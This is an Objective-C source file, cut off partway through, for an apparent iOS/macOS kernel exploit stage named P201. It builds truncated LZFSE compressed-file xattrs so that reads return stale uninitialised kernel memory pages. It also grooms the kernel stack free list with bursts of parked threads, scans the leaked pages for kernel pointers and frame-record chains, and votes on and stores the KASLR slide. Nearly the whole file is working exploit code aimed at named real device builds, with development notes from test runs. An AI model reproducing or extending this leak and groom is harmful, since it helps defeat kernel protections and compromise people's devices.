//
//  P201LzfseStalePage.m — P201: decmpfs type-11 LZFSE truncated-stream stale-page probe
//  + optional kernel-stack groom (clean-room re-implementation of published
//  mechanism facts; NO Terminus source or templates — GPL never enters this repo).
//
//  MECHANISM (technique facts):
//    A UF_COMPRESSED APFS file with an inline type-11 com.apple.decmpfs xattr
//    (16-byte header: u32 magic = 0x636d7066 -> LE memory bytes 'f','p','m','c',
//     u32 type = 11, u64 uncompressed_size, followed by the LZFSE bvxn stream)
//    decompresses into page-cache pages taken from the VM free list. If the
//    decoder under-produces and reports success/full size, pread copies the
//    untouched remainder of those free-list pages to userspace UNINITIALIZED.
//    Public support matrix: live on iOS 27.0-27.2.1, fixed in iOS 27.3 (24C65 =
//    expected fixed-class — this probe verifies that on-device with the right
//    magic rather than assuming), NOT a 26.x fix per that matrix => worth testing
//    on iPhone 12 (26.5 23F77) where a KASLR-pin leak would be fresh ground.
//
//  VERIFIED ON macOS 15.7.8 BEFORE WRITING (our own ctypes harness):
//    - magic 0x636d7066: setxattr=0, chflags(UF_COMPRESSED)=0, st_size becomes
//      65536 from a 0-byte data fork; magic 0x66706d63 (old P126B bug): st_size
//      stays 0, pread=0.
//    - cut=22 of a 64-byte bvxn stream for 698B plaintext: pread=65536, only 29
//      of 698 plaintext bytes produced, 58,245 nonzero stale bytes returned.
//    - type-1 verbatim inline (usize=payload bytes, attr_size=usize+16) engages
//      and returns exact payload (our ENGAGE CONTROL for 24C65 note 111).
//
//  STAGES:
//    E (always): ENGAGE CONTROL — valid type-1 verbatim marker xattr with the
//       corrected 0x636d7066 magic + chflags. Proves whether decmpfs engages
//       on this device at all (falsifies P126B v1-v3's bad-magic "gate closed").
//    A (always): type-11 LZFSE truncated bvxn probe (cuts 22 and 12), 32 reads
//       per shape with msync(MS_INVALIDATE). Scans returned bytes for nonzero
//       stale tail, kernel-band qwords (0xfffffe00../0xffffffe0..ee/0xfffffff..)
//       and frame-record chains (>=3 ascending 16B-aligned links in one page,
//       top byte 0xff). Saves best page (p201_best_page.bin) and frame-chain
//       saved-LR low32 words (p201_lr_lo32.txt) for the Mac offline slide vote
//       against the exact device kernelcache. Read-only w.r.t. the kernel
//       beyond reading our OWN file; hasKread stays NO.
//    B (ARM-GATED p201_arm.txt; kill switch p201_noarm.txt): bounded kernel-
//       stack free-list groom before each read burst — 4 rounds of 256
//       pthreads (16KB stacks) blocked together in read() on a shared pipe;
//       closing the write end wakes all with EOF so their kernel stacks free
//       in a burst; sleep across the ~5s stack_collect tick, then re-read the
//       type-11 file. Never jetsam-hogs RAM. One tap per force-quit.
//

#import "P201LzfseStalePage.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "LabKslideStore.h"
#import "LabKslideVoter.h"
#import "P201RAVoteData.h"

#import <Foundation/Foundation.h>
#import <compression.h>
#import <fcntl.h>
#import <pthread.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <TargetConditionals.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#if TARGET_OS_IPHONE
#import <os/proc.h>
#endif
/* v4: monotonic milliseconds since tap start — every Stage B step logs its offset,
 * so a device log shows whether a step was SLOW or never ran (iPad 26.7.1 v3 armed
 * run stopped between "[B-r0] begin" and the first thread-spawn line). */
static uint64_t g_p201_t0;
static uint64_t p201_ms(void) {
    static mach_timebase_info_data_t tb; static int once;
    if (!once) { mach_timebase_info(&tb); once = 1; }
    uint64_t t = mach_absolute_time() - g_p201_t0;
    return (uint64_t)((double)t * (double)tb.numer / (double)tb.denom / 1000000.0);
}
/* v4 FIX (root cause of the iPad8,7/26.7.1 armed "freeze"): the iOS branch of
 * this function recursed into ITSELF, so every ARMED tap on a real device
 * overflowed the calling thread's stack on the line right after
 * "[B-r0] begin round 1/5" + fsync — before the first thread was created.
 * The macOS harness only ever compiled the #else branch, so it never saw it.
 * os_proc_available_memory() = bytes this process may still dirty before jetsam. */
static uint64_t p201_avail_bytes(void) {
#if TARGET_OS_IPHONE
    return (uint64_t)os_proc_available_memory();
#else
    /* macOS harness: free+inactive+purgeable so the squeeze path is exercised off-device too. */
    vm_statistics64_data_t v;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64, (host_info64_t)&v, &cnt) != KERN_SUCCESS)
        return 1024ULL * 1024 * 1024;
    return ((uint64_t)v.free_count + (uint64_t)v.inactive_count + (uint64_t)v.purgeable_count)
           * (uint64_t)vm_kernel_page_size;
#endif
}

#define P201_BUILD     @"p201-lzfse-stalepage-v6-onslidevote-lock"
#define P201_MAGIC     0x636d7066u   /* LE bytes 'fpmc' */
#define P201_TYPE11    11u
#define P201_TYPE1     1u
#define P201_SIZE      65536u
#define P201_PLAIN     698u

static int g_p201_lfd = -1;


static int p201_kband(uint64_t q) {
    uint32_t hi = (uint32_t)(q >> 32);
    if (hi == 0xfffffe00u) return 1;
    if (hi >= 0xffffffe0u && hi <= 0xffffffeeu) return 2;
    if ((q >> 36) == 0xfffffffu && q != ~0ULL) return 3;   /* v4: 0xff..ff fill is not a pointer */
    return 0;
}

/* Find the longest 16-byte-aligned frame-record chain in a 16 KiB page:
 * a saved x29 in a 0xffffffxx page points at the next frame record in the
 * SAME page, strictly after the current record and 16B aligned. Each link's
 * saved LR is the qword beside it. Returns best chain length in links; when
 * lrWords is non-nil, appends saved-LR low32 values from chains of >=3 links. */
static NSMutableArray<NSNumber *> *g_v5_wideLR = nil;
/* v5: v2's exact accumulation rule (append LRs of EVERY chain with len>=3 from every starting
 * offset — that is what produced 36/55 votes for the true slide on 12/26 13:29), but using stack
 * arrays instead of allocating an NSMutableArray per candidate offset. */
static int p201_frame_chain(const uint8_t *page, NSMutableArray<NSNumber *> *lrWords) {
    const uint64_t *w = (const uint64_t *)(const void *)page;
    int best = 0;
    for (unsigned off = 0; off + 32u <= 16384u; off += 16u) {
        uint64_t fp = w[off / 8u];
        if ((fp >> 40) != 0xffffffULL) continue;
        uint64_t pgbase = fp & ~0x3fffULL;
        unsigned curOff = off;
        int len = 0;
        uint32_t lrs[256];
        while (len < 256) {
            uint64_t next = w[curOff / 8u];
            uint64_t lr   = w[curOff / 8u + 1u];
            if ((next >> 40) != 0xffffffULL || (next & ~0x3fffULL) != pgbase) break;
            unsigned nextOff = (unsigned)(next & 0x3fffULL);
            if ((nextOff & 15u) != 0 || nextOff <= curOff || nextOff + 16u > 16384u) break;
            if (g_v5_wideLR && g_v5_wideLR.count < 120000) [g_v5_wideLR addObject:@((unsigned)(lr & 0xffffffffu))];
            lrs[len] = (uint32_t)(lr & 0xffffffffu);
            len++;
            curOff = nextOff;
        }
        if (len > best) best = len;
        if (lrWords && len >= 3) {
            for (int i = 0; i < len; i++)
                if (lrWords.count < 120000) [lrWords addObject:@(lrs[i])];
        }
        if (best >= 64) break;
    }
    return best;
}

/* v5: join-reaped thread burst (v2's proven stack-free mechanism): create N threads parked in
 * read() on an empty pipe, close the write end (EOF wakes every reader at once) and pthread_join
 * ALL of them, so their kernel stacks are released and reaped BEFORE any read runs. */
static int g_p201_prfd = -1;
static volatile int g_p201_entered = 0;

static void *p201_park_fn(void *unused) {
    (void)unused;
    __sync_add_and_fetch(&g_p201_entered, 1);
    char c = 0;
    ssize_t r = read(g_p201_prfd, &c, 1);
    (void)r;
    return NULL;
}

static int p201_stack_burst(int nThreads) {
    if (nThreads < 1) nThreads = 1;
    if (nThreads > 512) nThreads = 512;
    int p[2] = {-1, -1};
    if (pipe(p) != 0) return -1;
    g_p201_prfd = p[0];
    g_p201_entered = 0;
    pthread_t *tids = calloc((size_t)nThreads, sizeof(pthread_t));
    if (!tids) { close(p[0]); close(p[1]); return -2; }
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 64 * 1024);
    int made = 0;
    for (int i = 0; i < nThreads; i++) {
        if (pthread_create(&tids[i], &attr, p201_park_fn, NULL) == 0) made++;
        else break;
    }
    for (int i = 0; i < 300 && g_p201_entered < made; i++) usleep(1000);
    usleep(20 * 1000);
    pthread_attr_destroy(&attr);
    close(p[1]);   /* EOF: every blocked read returns 0 immediately */
    for (int i = 0; i < made; i++) pthread_join(tids[i], NULL);
    free(tids);
    close(p[0]);
    g_p201_prfd = -1;
    return made;
}


typedef struct {
    long long bestGot;
    int bestPlainMatch;
    int bestNzTail;
    int bestKptrs;
    int bestChain;
    int totalKptrQwords;
    int totalChainPages;
    int readsReturnedFull;
    int readsPositive;
} P201Stats;

/* v2: per-16KB-page top-4 retainers — v1 saved the highest stale-byte page (a WiFi
 * bplist page) and overwrote the 546-kptr reads, plus frame chains alone missed
 * boundary pages. Keep top pages by per-page kband qwords AND by 0xffffff-band
 * words (catches unsigned x29 chains even when x30 is PAC-signed). */
static int g_topKp[4];
static uint8_t g_topKpPg[4][16384];
static int g_topStk[4];
static uint8_t g_topStkPg[4][16384];

static void p201_offer_top(int score, const uint8_t *pg, int *scores, uint8_t pages[4][16384]) {
    if (score <= 0) return;
    int pos = -1;
    for (int i = 0; i < 4; i++) if (score > scores[i]) { pos = i; break; }
    if (pos < 0) return;
    for (int j = 3; j > pos; j--) { scores[j] = scores[j - 1]; memcpy(pages[j], pages[j - 1], 16384); }
    scores[pos] = score;
    memcpy(pages[pos], pg, 16384);
}

static void p201_flush_sidecars(NSString *docs, uint8_t *bestPage, NSMutableArray<NSNumber *> *allLR) {
    [[NSData dataWithBytes:bestPage length:P201_SIZE] writeToFile:[docs stringByAppendingPathComponent:@"p201_best_page.bin"] atomically:YES];
    for (int i = 0; i < 4; i++) {
        if (g_topKp[i] > 0) {
            [[NSData dataWithBytes:g_topKpPg[i] length:16384] writeToFile:[docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p201_kp%d.bin", i]] atomically:YES];
        }
        if (g_topStk[i] > 0) {
            [[NSData dataWithBytes:g_topStkPg[i] length:16384] writeToFile:[docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p201_stk%d.bin", i]] atomically:YES];
        }
    }
    NSMutableString *m = [NSMutableString stringWithString:@"topKp: "];
    for (int i = 0; i < 4; i++) [m appendFormat:@"%d ", g_topKp[i]];
    [m appendString:@"\ntopStk: "];
    for (int i = 0; i < 4; i++) [m appendFormat:@"%d ", g_topStk[i]];
    /* v5: ALWAYS write p201_lr_lo32.txt (even when empty) so a stale file from an EARLIER boot
     * can never be mistaken for this boot's slide (this nearly happened after the 12/26 boot). */
    {
        NSMutableSet<NSNumber *> *seen = [NSMutableSet setWithArray:allLR];
        NSMutableString *txt = [NSMutableString string];
        for (NSNumber *n in seen) [txt appendFormat:@"%08x\n", n.unsignedIntValue];
        [txt writeToFile:[docs stringByAppendingPathComponent:@"p201_lr_lo32.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
        [m appendFormat:@"\nuniqueChainLR=%lu", (unsigned long)seen.count];
    }
    if (g_v5_wideLR) {
        NSMutableSet<NSNumber *> *seen = [NSMutableSet setWithArray:g_v5_wideLR];
        NSMutableString *txt = [NSMutableString string];
        for (NSNumber *n in seen) [txt appendFormat:@"%08x\n", n.unsignedIntValue];
        [txt writeToFile:[docs stringByAppendingPathComponent:@"p201_lr_wide.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
    }
    [m writeToFile:[docs stringByAppendingPathComponent:@"p201_pages_manifest.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
}


static void p201_read_burst(NSString *path, const uint8_t *plain, NSMutableString *log,
                            void (^L)(NSString *), P201Stats *st, NSString *label,
                            int nReads, uint8_t *bestPageBuf, NSMutableArray<NSNumber *> *allLR) {
    const char *cp = path.fileSystemRepresentation;
    int fd = open(cp, O_RDONLY);
    if (fd < 0) { L([NSString stringWithFormat:@"%@ open failed errno=%d", label, errno]); return; }
    void *map = mmap(NULL, P201_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) { L([NSString stringWithFormat:@"%@ mmap failed errno=%d", label, errno]); close(fd); return; }

    uint8_t *buf = malloc(P201_SIZE);
    if (!buf) { munmap(map, P201_SIZE); close(fd); return; }

    for (int r = 0; r < nReads; r++) {
        memset(buf, 0, P201_SIZE);
        msync(map, P201_SIZE, MS_INVALIDATE);
        ssize_t got = pread(fd, buf, P201_SIZE, 0);
        if (got > 0) st->readsPositive++;
        if (got == (ssize_t)P201_SIZE) st->readsReturnedFull++;
        int pmatch = 0;
        int limit = got > 0 ? (int)(got < P201_PLAIN ? got : P201_PLAIN) : 0;
        for (int i = 0; i < limit; i++) { if (buf[i] == plain[i]) pmatch++; else break; }
        /* pmatch here = contiguous prefix length */
        int nzTail = 0, kp = 0, chainPages = 0, bestCh = 0, ffFill = 0;
        if (got > (ssize_t)P201_PLAIN) {
            for (size_t i = P201_PLAIN; i < (size_t)got; i++) if (buf[i]) nzTail++;
            for (size_t w = (P201_PLAIN + 7u) & ~7u; w + 8u <= (size_t)got; w += 8u) {
                uint64_t q; memcpy(&q, buf + w, 8); if (q == ~0ULL) ffFill++;
            }
        }
        size_t fullPages = got > 0 ? ((size_t)got / 16384u) : 0;
        int readMaxPgKp = 0, readMaxPgStk = 0;
        for (size_t pg = 0; pg < fullPages; pg++) {
            const uint8_t *p = buf + pg * 16384u;
            int kpP = 0, stkP = 0;
            for (unsigned w = 0; w < 2048u; w++) {
                uint64_t q; memcpy(&q, p + w * 8u, 8);
                if (p201_kband(q)) { kp++; kpP++; }
                /* v5: also collect kernel-text-band qwords into the WIDE list (boundary return addresses
                 * whose frame chain leaves this page never reach len>=3; the voter handles noise). */
                { uint32_t hi32 = (uint32_t)(q >> 32);
                  if (g_v5_wideLR && hi32 >= 0xfffffff0u && hi32 <= 0xfffffff3u && q != ~0ULL && g_v5_wideLR.count < 120000)
                      [g_v5_wideLR addObject:@((uint32_t)(q & 0xffffffffu))]; }
                if ((q >> 40) == 0xffffffULL) stkP++;
            }
            int cl = p201_frame_chain(p, (allLR && allLR.count < 60000) ? allLR : nil);
            if (cl >= 3) { chainPages++; if (cl > bestCh) bestCh = cl; }
            readMaxPgKp = kpP > readMaxPgKp ? kpP : readMaxPgKp;
            readMaxPgStk = stkP > readMaxPgStk ? stkP : readMaxPgStk;
            p201_offer_top(kpP, p, g_topKp, g_topKpPg);
            p201_offer_top(stkP, p, g_topStk, g_topStkPg);
        }
        st->totalKptrQwords += kp;
        st->totalChainPages += chainPages;
        if (bestCh > st->bestChain) st->bestChain = bestCh;
        if (nzTail > st->bestNzTail || (kp > st->bestKptrs)) {
            st->bestNzTail = nzTail > st->bestNzTail ? nzTail : st->bestNzTail;
            st->bestKptrs = kp > st->bestKptrs ? kp : st->bestKptrs;
            if (bestPageBuf && got > 0) memcpy(bestPageBuf, buf, (size_t)(got < (ssize_t)P201_SIZE ? got : (ssize_t)P201_SIZE));
        }
        st->bestGot = got > st->bestGot ? got : st->bestGot;
        st->bestPlainMatch = pmatch > st->bestPlainMatch ? pmatch : st->bestPlainMatch;

        if (r < 3 || kp > 0 || readMaxPgStk > 16 || (got == 65536 && nzTail > 1024 && r < 6)) {
            L([NSString stringWithFormat:@"%@ r%d: pread=%zd prefixMatch=%d nzTail=%d kptrQwords=%d maxPgKp=%d maxPgStk=%d ffFill=%d chainPages=%d bestChain=%d",
               label, r, got, pmatch, nzTail, kp, readMaxPgKp, readMaxPgStk, ffFill, chainPages, bestCh]);
        }
    }
    free(buf);
    munmap(map, P201_SIZE);
    close(fd);
}


/* v6: on-device slide vote + per-boot lock into LabKslideStore (never calls commitSlide, hasKread stays NO).
 * Same vote math as tools/p201_slide_vote.py (C port verified to exact vote counts on two ground-truth boots). */
static void p201_try_vote_and_lock(NSString *docs, NSMutableArray<NSNumber *> *allLR, void (^L)(NSString *)) {
    NSString *osv = [LabDeviceProfile osversion] ?: @"";
    const uint32_t *offs = NULL, *ras = NULL;
    if ([osv isEqualToString:@"23F77"]) { offs = p201_offs_23F77; ras = p201_ras_23F77; }
    else if ([osv isEqualToString:@"23H30"]) { offs = p201_offs_23H30; ras = p201_ras_23H30; }
    else if ([osv isEqualToString:@"24C65"]) { offs = p201_offs_24C65; ras = p201_ras_24C65; }   /* 27.x leak TBD; table ready for any pointer-yielding leak */
    else {
        static BOOL s_warnedNoTable = NO;
        if (!s_warnedNoTable) { s_warnedNoTable = YES; L([NSString stringWithFormat:@"[kslide] no embedded RA table for osversion %@ — sidecars saved for offline p201_slide_vote.py", osv]); }
        return;
    }
    size_t n1 = allLR.count;
    NSMutableArray<NSNumber *> *wide = g_v5_wideLR ?: [NSMutableArray array];
    size_t cap = n1 + wide.count;
    if (cap == 0) return;
    uint32_t *buf = (uint32_t *)malloc(cap * sizeof(uint32_t));
    if (!buf) return;
    size_t k = 0;
    for (NSNumber *num in allLR) buf[k++] = num.unsignedIntValue;

    LabKslideVoteResult r = LabKslideVoteRun(buf, k, offs, ras);
    NSString *mode = @"chainLR";
    if (!r.ok && wide.count > 0) {
        for (NSNumber *num in wide) buf[k++] = num.unsignedIntValue;
        r = LabKslideVoteRun(buf, k, offs, ras);
        mode = @"chainLR+wideLR";
    }
    free(buf);

    uint64_t existing = 0; NSDictionary *emeta = nil;
    BOOL already = [LabKslideStore loadCurrentBootKslide:&existing meta:&emeta];
    if (r.ok) {
        if (!already) {
            [LabKslideStore recordKslide:r.slide votes:r.bestVotes runner:r.secondVotes words:r.distinctWords
                                  source:[NSString stringWithFormat:@"p201-vote-%@(%@)", P201_BUILD, mode] docs:docs];
            L([NSString stringWithFormat:@"[kslide] LOCKED ON DEVICE: slide=0x%llx votes=%d runner=%d distinctWords=%d via %@ -> boot_learning/<bootId>/kslide.json (+ merged into offsets.json). Leak-derived only; hasKread stays NO.",
               (unsigned long long)r.slide, r.bestVotes, r.secondVotes, r.distinctWords, mode]);
        } else if (existing == r.slide) {
            static uint64_t s_lastConfirmed = 0;
            if (s_lastConfirmed != existing) {
                s_lastConfirmed = existing;
                L([NSString stringWithFormat:@"[kslide] already locked this boot (0x%llx) — confirmed again by %@ votes=%d.", (unsigned long long)existing, mode, r.bestVotes]);
            }
        } else {
            L([NSString stringWithFormat:@"[kslide] CONFLICT: current vote gives 0x%llx (votes %d) vs already-locked 0x%llx — KEEPING existing lock, flagging for review. hasKread=NO.",
               (unsigned long long)r.slide, r.bestVotes, (unsigned long long)existing]);
        }
    } else {
        static int s_belowCount = 0;
        if (s_belowCount < 5) {
            s_belowCount++;
            L([NSString stringWithFormat:@"[kslide] below confidence gate at this flush (words=%d bestSlide=0x%llx best=%d runner=%d) — sidecars still saved; later rounds may find more chains.",
               r.distinctWords, (unsigned long long)r.slide, r.bestVotes, r.secondVotes]);
        }
    }
}

@implementation P201LzfseStalePage

+ (NSString *)tap {
    g_p201_t0 = mach_absolute_time();
    NSMutableString *log = [NSMutableString string];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
    NSString *lp = [docs stringByAppendingPathComponent:@"p201_lzfse_log.txt"];
    unlink([docs stringByAppendingPathComponent:@"p201_lr_lo32.txt"].fileSystemRepresentation);
    unlink([docs stringByAppendingPathComponent:@"p201_lr_wide.txt"].fileSystemRepresentation);
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_p201_lfd = lfd;
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (g_p201_lfd >= 0 && s) {
            const char *c = s.UTF8String;
            if (c) { write(g_p201_lfd, c, strlen(c)); write(g_p201_lfd, "\n", 1); }
        }
    };

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSwitch = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_noarm.txt"]];
    BOOL armB = !killSwitch && [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_arm.txt"]];

    L([NSString stringWithFormat:@"=== p201 session %@ BUILD %@ ===", LabLocalMilitaryNow() ?: @"?", P201_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@  build %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?", [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?"]);
    L(@"P201: clean-room type-11 LZFSE bvxn truncated-stream stale-page probe (mechanism from Terminus's published leak technique; ZERO Terminus code — GPL stays out). Magic = 0x636d7066 (LE 'fpmc' — fixes P126B's byte-swapped magic). Public matrix: live 27.0-27.2.1, FIXED in 27.3 (so 24C65 expected fixed-class — verified here), NOT listed as a 26.x fix -> PRIME test target = iPhone 12 (26.5 23F77) where stale kernel-stack pages give a KASLR pin. hasKread stays NO (kread32 gate).");
    L([NSString stringWithFormat:@"[gate] kill switch p201_noarm.txt=%@  stage B (stack groom)=%@ (p201_arm.txt)",
       killSwitch ? @"PRESENT-ABORT-ALL" : @"absent", armB ? @"ARMED" : @"off"]);
    if (killSwitch) {
        L(@"p201_noarm.txt present — exiting per kill-switch law. hasKread=NO.");
        if (g_p201_lfd >= 0) { close(g_p201_lfd); g_p201_lfd = -1; }
        return log;
    }

    /* ---- E: ENGAGE CONTROL (type-1 verbatim, corrected magic) ---- */
    uint8_t *plain = malloc(P201_PLAIN);
    for (unsigned i = 0; i < P201_PLAIN; i++) plain[i] = (uint8_t)(0x80u + (i % 26u));

    NSString *engPath = [docs stringByAppendingPathComponent:@"p201_engage_t1.bin"];
    {
        const char *ep = engPath.fileSystemRepresentation;
        unlink(ep);
        int efd = open(ep, O_CREAT | O_TRUNC | O_RDWR, 0600);
        if (efd >= 0) close(efd);
        size_t elen = 16 + 1024;   /* inline xattr budget: <=3072 verified on macOS; >=3800 silently declines UF_COMPRESSED */
        uint8_t *ex = malloc(elen);
        uint32_t mg = P201_MAGIC, ty = P201_TYPE1; uint64_t us = 1024;
        memcpy(ex, &mg, 4); memcpy(ex + 4, &ty, 4); memcpy(ex + 8, &us, 8);
        for (int i = 0; i < 1024; i++) ex[16 + i] = (uint8_t)(0x5A ^ (i & 0xff));
        errno = 0; int sx = setxattr(ep, "com.apple.decmpfs", ex, elen, 0, XATTR_NOFOLLOW);
        int se = sx ? errno : 0;
        errno = 0; int cf = chflags(ep, UF_COMPRESSED);
        int ce = cf ? errno : 0;
        free(ex);
        struct stat st = {0}; stat(ep, &st);
        int rfd = open(ep, O_RDONLY); int oe = rfd < 0 ? errno : 0;
        uint8_t rb[1024]; ssize_t g = rfd >= 0 ? pread(rfd, rb, sizeof rb, 0) : -1;
        if (rfd >= 0) close(rfd);
        int exact = 0;
        if (g == 1024) {
            exact = 1;
            for (int i = 0; i < 1024; i++) if (rb[i] != (uint8_t)(0x5A ^ (i & 0xff))) { exact = 0; break; }
        }
        L([NSString stringWithFormat:@"[E] ENGAGE CONTROL (type-1 verbatim 1024B marker, magic 0x636d7066): setxattr=%d(errno %d) chflags=%d(errno %d) st_size=%lld open=%d(err %d) pread=%zd EXACT_XATTR_PAYLOAD=%@",
           sx, se, cf, ce, (long long)st.st_size, rfd, oe, g, exact ? @"YES — DECMPFS ENGAGED (P126B gate-closed verdict REFUTED: its magic AND its 0x8000 inline size both exceeded inline budget)" : @"no (plain/short/denied)"]);
        unlink(ep);
    }

    /* ---- Craft type-11 LZFSE streams ---- */
    uint8_t enc[1024];
    size_t slen = compression_encode_buffer(enc, sizeof enc, plain, P201_PLAIN, NULL, COMPRESSION_LZFSE);
    L([NSString stringWithFormat:@"[setup] LZFSE encode %uB -> %zuB, magic=%c%c%c%c", P201_PLAIN, slen,
       slen >= 4 ? enc[0] : '?', slen >= 4 ? enc[1] : '?', slen >= 4 ? enc[2] : '?', slen >= 4 ? enc[3] : '?']);
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableArray<NSNumber *> *cutsUsed = [NSMutableArray array];
    if (slen >= 40 && memcmp(enc, "bvxn", 4) == 0) {
        int cuts[2] = {22, 12};
        for (int ci = 0; ci < 2; ci++) {
            int cut = cuts[ci];
            size_t useLen = slen - (size_t)cut;
            NSString *p = [docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p201_lz_cut%d.bin", cut]];
            const char *cp = p.fileSystemRepresentation;
            unlink(cp);
            int f = open(cp, O_CREAT | O_TRUNC | O_RDWR, 0600);
            if (f >= 0) close(f);
            size_t xlen = 16 + useLen;
            uint8_t *xb = malloc(xlen);
            uint32_t mg = P201_MAGIC, ty = P201_TYPE11; uint64_t us = P201_SIZE;
            memcpy(xb, &mg, 4); memcpy(xb + 4, &ty, 4); memcpy(xb + 8, &us, 8);
            memcpy(xb + 16, enc, useLen);
            errno = 0; int sx = setxattr(cp, "com.apple.decmpfs", xb, xlen, 0, XATTR_NOFOLLOW);
            int se = sx ? errno : 0;
            errno = 0; int cf = chflags(cp, UF_COMPRESSED);
            int ce = cf ? errno : 0;
            free(xb);
            struct stat st = {0}; stat(cp, &st);
            L([NSString stringWithFormat:@"[setup] cut=%d stream=%zuB: setxattr=%d(err %d) chflags=%d(err %d) st_size=%lld",
               cut, useLen, sx, se, cf, ce, (long long)st.st_size]);
            if (st.st_size == (off_t)P201_SIZE) {
                [paths addObject:p]; [cutsUsed addObject:@(cut)];
            } else {
                L([NSString stringWithFormat:@"[setup] cut=%d NOT ENGAGED (st_size != 65536) — skipping reads on this file", cut]);
                unlink(cp);
            }
        }
    }

    uint8_t *bestPage = calloc(1, P201_SIZE);
    NSMutableArray<NSNumber *> *allLR = [NSMutableArray array];
    g_v5_wideLR = [NSMutableArray array];

    if (paths.count == 0) {
        L(@"[A] no engaged type-11 file (chflags/xattr blocked or fixed-class validation) — clean negative for unarmed route.");
    } else {
        for (NSUInteger pi = 0; pi < paths.count; pi++) {
            P201Stats st = {0};
            L([NSString stringWithFormat:@"[A] ungroomed type-11 burst (cut %d):", [cutsUsed[pi] intValue]]);
            p201_read_burst(paths[pi], plain, log, L, &st, @"[A-raw]", 32, bestPage, allLR);
            L([NSString stringWithFormat:@"[A] cut %d summary: fullReads=%d posReads=%d maxGot=%lld maxPrefix=%d maxNzTail=%d maxKptrQwordsInOneRead(last-best-basis)=%d bestChainLinks=%d totalChainPages=%d totalKptrQwords=%d",
               [cutsUsed[pi] intValue], st.readsReturnedFull, st.readsPositive, st.bestGot, st.bestPlainMatch,
               st.bestNzTail, st.bestKptrs, st.bestChain, st.totalChainPages, st.totalKptrQwords]);
            if (st.readsReturnedFull == 32 && st.bestNzTail < 64) {
                L([NSString stringWithFormat:@"[A] cut %d verdict: FIXED-CLASS SHAPE (full-size read but tail zero/initialized — no stale disclosure observed in 32 reads)", [cutsUsed[pi] intValue]]);
            }
        }
    }

    /* v3: persist Stage A's ungroomed pages to Documents IMMEDIATELY, before Stage B ever runs.
     * On 09:38 run ungroomed pages already had maxPgKp=213 — v2 held them in RAM and stalled before writing. */
    p201_flush_sidecars(docs, bestPage, allLR);
    p201_try_vote_and_lock(docs, allLR, L);
    L([NSString stringWithFormat:@"[A-pages] flushed ungroomed top pages now (survives any Stage B interrupt): manifest topKp=%d/%d/%d/%d topStk=%d/%d/%d/%d",
       g_topKp[0], g_topKp[1], g_topKp[2], g_topKp[3], g_topStk[0], g_topStk[1], g_topStk[2], g_topStk[3]]);
    if (g_p201_lfd >= 0) fsync(g_p201_lfd);

    /* ---- B: ARM-GATED stack-park groom + immediate reclaim ---- */
    if (armB && paths.count > 0) {
        /* v5b: v5 STALLED inside round 0 right after [B-r0-imm] (log static for >60s, app alive and
         * dispatching touch events on main thread -> worker blocked in squeeze/post-squeeze pread).
         * Squeeze is now OPT-IN via p201_squeeze_arm.txt; default = 30 fast rounds of burst+immediate
         * reads with NO memory-pressure window, flushing after EVERY round. */
        BOOL doSqueeze = ![fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_nosqueeze.txt"]] && ![fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_noarm.txt"]];   /* v6: squeeze back ON by default — v5's squeeze is what produced the stack chains */
        int nRounds = doSqueeze ? 5 : 30;
        L([NSString stringWithFormat:@"[B] v5b ARMED: %d rounds x 384 join-reaped threads; squeeze=%@; IMMEDIATE post-free reads each round, sidecars flushed EVERY round", nRounds, doSqueeze ? @"ON (p201_squeeze_arm.txt)" : @"OFF by default"]);
        if (g_p201_lfd >= 0) fsync(g_p201_lfd);
        for (int round = 0; round < nRounds; round++) {
            if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_noarm.txt"]]) {
                L(@"[B] p201_noarm.txt present mid-run — stopping Stage B cleanly (sidecars already flushed).");
                break;
            }
            uint64_t avail0 = p201_avail_bytes();
            int burstMade = p201_stack_burst(384);
            L([NSString stringWithFormat:@"[B-r%d] burst joined %d threads (+%llums since tap) — IMMEDIATE post-free reads (16/file) before any squeeze", round, burstMade, (unsigned long long)p201_ms()]);
            P201Stats bst = {0};
            for (NSUInteger pi = 0; pi < paths.count; pi++) {
                p201_read_burst(paths[pi], plain, log, L, &bst, [NSString stringWithFormat:@"[B-r%d-imm-c%@]", round, cutsUsed[pi]], 16, bestPage, allLR);
            }
            p201_flush_sidecars(docs, bestPage, allLR);
            p201_try_vote_and_lock(docs, allLR, L);
            L([NSString stringWithFormat:@"[B-r%d-imm] summary (+%llums): maxKp=%d bestChain=%d chainPages=%d uniqueLRSoFar=%lu", round, (unsigned long long)p201_ms(), bst.bestKptrs, bst.bestChain, bst.totalChainPages, (unsigned long)allLR.count]);
            if (g_p201_lfd >= 0) fsync(g_p201_lfd);

            size_t sqSize = 0;
            if (doSqueeze && avail0 >= 400ULL * 1024 * 1024) {
                size_t want = (size_t)(avail0 * 22 / 100);
                if (want > 80UL * 1024 * 1024) want = 80UL * 1024 * 1024;
